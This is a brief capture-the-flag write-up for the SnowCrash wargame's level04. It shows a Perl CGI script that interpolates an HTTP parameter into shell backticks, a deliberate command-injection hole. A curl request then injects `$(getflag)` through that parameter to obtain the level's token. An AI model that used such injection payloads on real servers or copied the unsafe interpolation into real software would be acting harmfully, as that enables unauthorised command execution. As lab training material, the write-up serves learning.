__
First thing we see it's a pearl file `level04.pl`
```
level04@SnowCrash:/var/www/level04$ cat level04.pl 
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));
```
The script indicates there should be an http server runing on the ip of the box at port 4747. Also at execution it will print the params sent trough the http request.
__
The script is vulnerable to command injections wich let's us run the (getflag) as the user running the http server
```
level04@SnowCrash:~$ curl '192.168.118.148:4747?x=$(getflag)'
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap
```